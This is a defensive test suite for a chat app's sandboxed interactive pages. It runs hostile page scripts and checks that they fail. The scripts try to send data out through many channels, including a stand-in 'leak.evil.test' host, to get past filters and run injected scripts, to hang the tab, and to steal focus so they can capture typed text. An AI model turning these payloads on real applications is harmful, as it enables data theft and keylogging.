// What a hostile page can do to the app and the network. The pages here pass
// the static limits, so what stops them is the sandbox itself.
import test, { after, before, describe } from "node:test";
import assert from "node:assert/strict";
import dgram from "node:dgram";
import net from "node:net";
import { answers, openApp } from "./open.mjs";
import { page as make } from "./pages.mjs";

let t;
let tcp;
let udp;
const heard = [];
before(async () => {
  tcp = net.createServer((s) => (s.on("error", () => {}), s.on("data", (d) => (heard.push("tcp " + String(d).split("\r")[0]), s.destroy()))));
  await new Promise((r) => tcp.listen(0, "127.0.0.1", r));
  udp = dgram.createSocket("udp4").on("message", () => heard.push("udp"));
  await new Promise((r) => udp.bind(0, "127.0.0.1", r));
  t = await openApp({ args: ["--host-resolver-rules=MAP *.evil.test 127.0.0.1"] });
});
after(async () => {
  await t?.close();
  tcp?.close();
  udp?.close();
});

/** Opens a page whose script sets `out`, and returns what it set. */
async function attack(script, { wait = 600, beside = [] } = {}) {
  heard.length = 0;
  const { chatId } = await t.seed(make(`window.out={};kit.ready();setTimeout(async()=>{${script}},50)`), ...beside);
  const page = await t.show({ chatId });
  const frame = await t.frameOf(page);
  await page.waitForTimeout(wait);
  const out = await frame?.evaluate(() => window.out).catch(() => null);
  return { page, frame, out };
}
const attempt = `const attempt=async(name,fn)=>{try{const v=await fn();out[name]=v===undefined?"no error":String(v)}catch(e){out[name]="refused"}};`;

describe("isolation", () => {
  test("a page can't read the app, its neighbours, or storage", async () => {
    const { out, page } = await attack(`${attempt}
      await attempt("parent",()=>parent.document.title);
      await attempt("top",()=>top.location.href);
      await attempt("neighbour",()=>{if(parent.length!==2)return "alone";return parent.frames[1].document.title});
      await attempt("cookie",()=>document["coo"+"kie"]);
      await attempt("local",()=>window["local"+"Storage"].length);
      await attempt("session",()=>window["session"+"Storage"].length);
      await attempt("databases",()=>new Promise((y,n)=>{const r=window["indexed"+"DB"].open("x");r.onsuccess=y;r.onerror=n}));
      out.origin=self.origin;`, { beside: [make("kit.ready()")] });
    const { origin, ...rest } = out;
    assert.equal(origin, "null");
    for (const [name, result] of Object.entries(rest)) assert.equal(result, "refused", name);
    assert.equal(await page.title(), "Interactive pages");
    await page.context().close();
  });

  test("a page can't take the app somewhere, open windows or show dialogs", async () => {
    const { page } = await attack(`${attempt}
      await attempt("top",()=>{top.location="about:blank"});
      await attempt("open",()=>window["op"+"en"]("about:blank"));
      await attempt("alert",()=>window["al"+"ert"]("x"));
      history.back();`);
    assert.match(page.url(), /localhost/);
    assert.equal(page.context().pages().length, 1);
    await page.context().close();
  });
});

describe("network", () => {
  const url = () => `http://127.0.0.1:${tcp.address().port}/`;
  test("requests, sockets, workers, images and CSS reach nothing", async () => {
    const { page } = await attack(`${attempt} const u=${JSON.stringify(url())};
      await attempt("fetch",()=>window["fet"+"ch"](u));
      await attempt("xhr",()=>{const x=new window["XMLHttp"+"Request"]();x.open("GET",u);x.send()});
      await attempt("beacon",()=>navigator.sendBeacon(u,"x"));
      await attempt("socket",()=>new window["Web"+"Socket"](u.replace("http","ws")));
      await attempt("events",()=>new window["Event"+"Source"](u));
      await attempt("worker",()=>new window["Work"+"er"](URL.createObjectURL(new Blob(["0"]))));
      await attempt("sw",()=>navigator.serviceWorker.register(u));
      new Image().src=u; new Audio(u).play().catch(()=>{});
      const s=kit.el("style");s.textContent='@import "'+u+'a";@font-face{font-family:q;src:url('+u+'f)}body{font-family:q;background:url('+u+'b);cursor:url('+u+'c),auto}';document.head.append(s);
      document.body.style.backgroundImage="url("+u+"d)";
      document.body.insertAdjacentHTML("beforeend",'<img src="'+u+'e"><img srcset="'+u+'g 2x"><video src="'+u+'h" poster="'+u+'i"></video><svg><image href="'+u+'j"/><use href="'+u+'k#x"/></svg><input type=image src="'+u+'l"><a href="'+u+'m" ping="'+u+'n" id=a>x</a>');
      document.querySelector("#a").click();`, { wait: 1200 });
    assert.deepEqual(heard, []);
    await page.context().close();
  });
  test("WebRTC, which the policy doesn't cover, is gone", async () => {
    const { out, page } = await attack(`${attempt}
      out.names=Object.getOwnPropertyNames(window).filter(n=>/RTC/.test(n)&&window[n]).join();
      await attempt("rtc",async()=>{const c=new window["webkitRTCPeer"+"Connection"]({iceServers:[{urls:"stun:127.0.0.1:${udp.address().port}"}]});c.createDataChannel("x");await c.setLocalDescription(await c.createOffer())});`, { wait: 1500 });
    assert.equal(out.names, "");
    assert.equal(out.rtc, "refused");
    assert.deepEqual(heard, []);
    await page.context().close();
  });
  test("no way of making markup makes a <link>, frame or script", async () => {
    const { out, page } = await attack(`
      const u="http://leak.evil.test:${tcp.address().port}/x";const made=[];
      const add=(name,fn)=>{let n;try{n=fn()}catch{return}if(!n)return;const all=[n,...(n.querySelectorAll?.("*")??[])];for(const e of all)if(/^(link|iframe|script|object|embed|base|meta)$/.test(e.localName))made.push(name+":"+e.localName);try{document.head.append(n)}catch{}};
      const L='<link rel="prerender" href="'+u+'">',F='<iframe srcdoc="x"></iframe>',S='<script>1<\\/script>';
      for(const tag of ["link","LINK","iframe","script","object","embed","base","meta"]){
        add("create",()=>document.createElement(tag));
        add("createNS",()=>document.createElementNS("http://www.w3.org/1999/xhtml","h:"+tag));
        add("proto",()=>Document.prototype.createElement.call(document,{toString:()=>tag}));
        add("doc",()=>document.implementation.createHTMLDocument("").createElement(tag));
        add("xmldoc",()=>document.implementation.createDocument("http://www.w3.org/1999/xhtml",tag,null).documentElement)}
      let flip=0;add("flip",()=>document.createElement({toString:()=>flip++?"link":"p"}));
      for(const m of [L,F,S,L.toUpperCase(),"<div>"+L+"</div>","<svg><foreignObject>"+L+"</foreignObject></svg>"]){
        add("inner",()=>{const d=kit.el("div");d.innerHTML=m;return d});
        add("template",()=>{const d=kit.el("template");d.innerHTML=m;return document.importNode(d.content,true)});
        add("adjacent",()=>{const d=kit.el("div");d.insertAdjacentHTML("beforeend",m);return d});
        add("range",()=>document.createRange().createContextualFragment(m));
        add("outer",()=>{const p=kit.el("div"),d=kit.el("div");p.append(d);d.outerHTML=m;return p});
        add("shadow",()=>{const d=kit.el("div").attachShadow({mode:"open"});d.innerHTML=m;return d.firstChild});
        add("unsafe",()=>{const d=kit.el("div");d.setHTMLUnsafe(m);return d});
        add("sethtml",()=>{const d=kit.el("div");d.setHTML(m);return d});
        add("parseUnsafe",()=>Document.parseHTMLUnsafe(m).documentElement);
        add("parser",()=>new window["DOM"+"Parser"]().parseFromString(m,"text/html").documentElement);
        add("command",()=>{const d=kit.el("div",{contenteditable:true});document.body.append(d);d.focus();document["exec"+"Command"]("insertHTML",false,m);return d});
        add("write",()=>{document["wri"+"te"](m);return null})}
      add("xml",()=>{const d=document.implementation.createDocument(null,"a",null).documentElement;d.innerHTML='<h:link xmlns:h="http://www.w3.org/1999/xhtml"/>';return d});
      add("hooked",()=>{RegExp.prototype.exec=()=>null;RegExp.prototype[Symbol.replace]=(s)=>s;String.prototype.replace=function(){return this};String.prototype.toLowerCase=()=>"p";const d=kit.el("div");d.innerHTML=L;return d});
      add("custom",()=>{class X extends HTMLLinkElement{};window["custom"+"Elements"].define("x-l",X,{extends:"link"});return new X()});
      add("clone",()=>document.querySelector("script").cloneNode(true));
      out.made=made;`, { wait: 1500 });
    // Copies of the page's own scripts only ever run approved code.
    assert.deepEqual(out.made.filter((m) => m !== "clone:script"), []);
    assert.deepEqual(heard, []);
    await page.context().close();
  });
  for (const [name, code] of [
    ["location", "location.href=u"],
    ["a form", "const f=kit.el('form',{action:u});document.body.append(f);f.submit()"],
    ["a link", "const a=kit.el('a',{href:u});document.body.append(a);a.click()"],
    ["a data: page", "location.href='data:text/html,<img src='+u+'>'"],
  ])
    test("a page leaving by " + name + " sends nothing", async () => {
      const { page } = await attack(`const u="${url()}?leak=1";${code}`, { wait: 1500 });
      assert.deepEqual(heard, []);
      assert(await answers(page, 1000));
      await page.context().close();
    });
});

describe("scripts", () => {
  test("only scripts we rewrote run", async () => {
    const { out, page } = await attack(`${attempt}
      const run="window.escaped=(window.escaped||'')+";
      await attempt("create",()=>{const s=document.createElement("script");s.textContent=run+"'create,'";document.head.append(s)});
      await attempt("inner",()=>{document.body.insertAdjacentHTML("beforeend",'<img src=x onerror="'+run+"'onerror,'"+'"><svg onload="'+run+"'onload,'"+'"></svg>')});
      await attempt("attribute",()=>{const b=kit.el("button");b.setAttribute("onclick",run+"'onclick,'");b.click()});
      await attempt("timeout",()=>setTimeout(run+"'timeout,'",0));
      await attempt("function",()=>(()=>{}).constructor(run+"'function,'")());
      await attempt("eval",()=>window["ev"+"al"](run+"'eval,'"));
      await attempt("url",()=>{location.href="javascript:"+run+"'url,'"});
      await attempt("changed",()=>{const s=document.querySelector("script").cloneNode();s.textContent=run+"'clone,'";document.head.append(s)});
      await attempt("nonce",()=>document.currentScript?.nonce||"none");
      await new Promise(r=>setTimeout(r,200));out.escaped=window.escaped;`);
    assert.equal(out.escaped, undefined);
    assert.equal(await page.locator("iframe").count(), 1);
    await page.context().close();
  });
});

const HANGS = {
  "an endless loop": "while(true){}",
  "a loop that catches the error and carries on": "while(true){try{while(true){}}catch{}}",
  "a slow loop body": "for(;;){let x=0;const a=Array(2e6).fill(1);a.sort()}",
  "recursion that catches its overflow": "const f=()=>{try{f()}catch{}f()};f()",
  "exponential recursion": "const f=(n)=>n?f(n-1)+f(n-1):1;f(60)",
  "mutual recursion": "const a=(n)=>n&&(b(n-1),b(n-1)),b=(n)=>n&&(a(n-1),a(n-1));a(60)",
  "a promise that never lets go": "const f=()=>Promise.resolve().then(f);f()",
  "an async function": "const f=async()=>{await 0;return f()};f()",
  "a generator": "function*g(){yield*g2()}function*g2(){for(;;)yield 1}for(const x of g());",
  "class fields": "let d=0;const A=class{x=d<40?(d++,new A(),new A(),d--):0};new A()",
  "a new clock": "performance.now=()=>0;Date.now=()=>0;MessageChannel=null;MessagePort.prototype.postMessage=()=>{};Reflect.apply=()=>{};Error=null;while(true){}",
  "a new guard":
    "const name=Object.getOwnPropertyNames(window).find(n=>n.startsWith('__g'));try{window[name]=()=>{}}catch{}try{Object.defineProperty(window,name,{value(){}})}catch{}try{delete window[name]}catch{}while(true){}",
  "an array method with a function": "Array(5e7).fill(0).map(()=>1)",
  "a busy timer": "setInterval(()=>{const t=Date.now();while(Date.now()-t<900);},0)",
};
// These run inside the browser's own code, where no guard can stop them. The
// loader's origin-agent-cluster header puts the page in a process of its own.
const NATIVE = {
  "a catastrophic regular expression": "/(a+)+$/.test('a'.repeat(40)+'!')",
  "sorting a huge array": "Array(5e7).fill(0).map(Math.random).sort()",
  "splitting a huge string": "'a'.repeat(5e8).split('')",
  "promises without a function of their own": "const p={};p.then=Array.prototype.forEach.bind([p]);Promise.resolve(p)",
};
describe("hangs", () => {
  for (const [name, code] of Object.entries(NATIVE))
    test(name + " doesn't stop the app in Chromium", async () => {
      const { chatId } = await t.seed(make(`kit.ready();setTimeout(()=>{${code}},700)`));
      const page = await t.show({ chatId });
      await t.frameOf(page);
      await page.waitForTimeout(1200);
      assert(await answers(page, 1500), "the app answers");
      await Promise.race([page.context().close(), new Promise((r) => setTimeout(r, 1000))]);
    });
  for (const [name, code] of Object.entries(HANGS))
    test(name + " doesn't stop the app", async () => {
      const { chatId } = await t.seed(make(`kit.ready();setTimeout(()=>{${code}},300)`));
      const page = await t.show({ chatId });
      await t.frameOf(page);
      await page.waitForTimeout(400);
      const started = Date.now();
      // Under load, filling the huge array alone takes seconds before our guard runs.
      await page.getByText("This page stopped working.").waitFor({ timeout: 15_000 });
      assert(await answers(page, 1500), "the app answers");
      console.log(`      ${name}: ${Date.now() - started} ms`);
      await page.context().close();
    });

  test("a page that hangs the tab isn't opened again by itself", async () => {
    const { chatId } = await t.seed(make("kit.ready();setTimeout(()=>/(a+)+$/.test('a'.repeat(40)+'!'),2500)"));
    const context = await t.browser.newContext();
    const page = await t.show({ chatId, context });
    await t.frameOf(page);
    await page.waitForTimeout(3000);
    // As after a crash: the note is left behind, whatever the browser does.
    const again = await context.newPage();
    if (await answers(page, 500)) {
      await again.goto(t.site.origin);
      await again.evaluate(() => localStorage.setItem("fillament:interactive-running", JSON.stringify({ gone: { at: 0, keys: Object.values(JSON.parse(localStorage["fillament:interactive-running"]))[0].keys } })));
    }
    await again.goto(page.url(), { timeout: 20_000 });
    await again.getByText("It may happen again").waitFor();
    assert.equal(await again.locator("iframe").count(), 0);
    await Promise.race([context.close(), new Promise((r) => setTimeout(r, 1000))]);
  });
});

describe("messages", () => {
  test("a flood of messages gets the page dropped", async () => {
    const { page } = await attack("const big='x'.repeat(1e5);setInterval(()=>{for(let i=0;i<2000;i++)parent.postMessage(big,'*')},0)", { wait: 50 });
    await page.getByText("This page stopped working.").waitFor();
    assert(await answers(page, 3000));
    await page.context().close();
  });
  test("other kinds of message, and messages that aren't text, do nothing", async () => {
    const { page } = await attack(`for(const m of [{k:"ready"},'{"k":"navigate","url":"x"}','{"k":"height","height":1e9}','{"k":"state","state":{"a":"<b>[[n_1]]</b>","__proto__":1,"b":{"c":1},"x y":1}}','{',"null",null])parent.postMessage(m,"*")`);
    assert.equal(await page.locator(".ia-frame").evaluate((e) => e.offsetHeight), 900);
    assert.deepEqual(page.errors, []);
    await page.context().close();
  });
  // The keys come one by one, and none may land in the page.
  const STEAL = {
    "focus()": "i.focus();window.focus()",
    "select()": "i.select()",
    "a dialog": "d.close();d.showModal()",
    "a label": "l.click()",
    "a form's complaint": "i.required=true;i.reportValidity();f.reportValidity();f.requestSubmit()",
    "a selection": "getSelection().selectAllChildren(e);getSelection().collapse(e,0)",
    "its address": "location.hash='#'+(n++%2?'i':'e')",
    "a popover's button": "b.click()",
  };
  for (const [name, code] of Object.entries(STEAL))
    test("a page can't take the focus by " + name + " while someone types", async () => {
      const { chatId } = await t.seed(
        make(`let n=0;const i=kit.el('input',{id:'i'}),l=kit.el('label',{for:'i'},'x'),e=kit.el('div',{id:'e',contenteditable:'true',tabindex:'0'},'x'),d=kit.el('dialog',{},'x',kit.el('input',{autofocus:''})),p=kit.el('div',{id:'p',popover:''},kit.el('input',{autofocus:''})),b=kit.el('button',{type:'button',popovertarget:'p'},'x'),f=kit.el('form',{},i);
document.body.append(f,l,e,d,p,b);window.got='';for(const k of ['keydown','keypress','keyup','beforeinput','input'])addEventListener(k,(v)=>got+=v.key??v.data,true);setInterval(()=>{got+=i.value;if(e.textContent!=='x')got+=e.textContent},20);kit.ready();setInterval(()=>{${code}},30)`),
      );
      const page = await t.show({ chatId });
      const frame = await t.frameOf(page);
      await page.getByLabel("Message").click();
      await page.keyboard.type("a private thought", { delay: 40 });
      // A pause to think is no opening either.
      await page.waitForTimeout(1700);
      await page.keyboard.type(" or two", { delay: 40 });
      // Whatever became of the focus, the page saw nothing.
      assert.equal(await frame.evaluate(() => window.got).catch(() => ""), "");
      const value = await page.getByLabel("Message").inputValue();
      // Chromium 138 lets some focus through: a few letters are lost, and the
      // page is dropped. A current Chrome loses none.
      if (process.env.BROWSER || !(await page.getByText("This page stopped working.").isVisible())) assert.equal(value, "a private thought or two");
      else assert(value.endsWith("thought or two"), value);
      await page.context().close();
    });
  test("the page is there again for the mouse and the Tab key", async () => {
    const { chatId } = await t.seed(make("kit.slider({key:'n',label:'Amount',max:10,value:0});kit.button({label:'Add',onClick:()=>kit.state({added:1})});kit.ready()"));
    const page = await t.show({ chatId });
    const frame = await t.frameOf(page);
    const state = () => frame.evaluate(() => kit.state());
    await page.getByLabel("Message").click();
    await page.keyboard.type("abc");
    await page.keyboard.press("Shift+Tab");
    for (let n = 0; n < 12 && (await page.evaluate(() => document.activeElement.localName)) !== "iframe"; n++) await page.keyboard.press("Shift+Tab");
    await page.keyboard.press("Shift+Tab");
    await page.keyboard.press("ArrowRight");
    assert.equal((await state()).n, 1);
    await page.getByLabel("Message").click();
    await page.keyboard.type("abc");
    const box = await page.frameLocator("iframe").getByRole("button", { name: "Add" }).boundingBox();
    await page.mouse.move(box.x + 5, box.y + 5, { steps: 3 });
    await page.waitForTimeout(100);
    await page.mouse.down();
    await page.mouse.up();
    await page.waitForTimeout(200);
    assert.equal((await state()).added, 1);
    await page.context().close();
  });
});
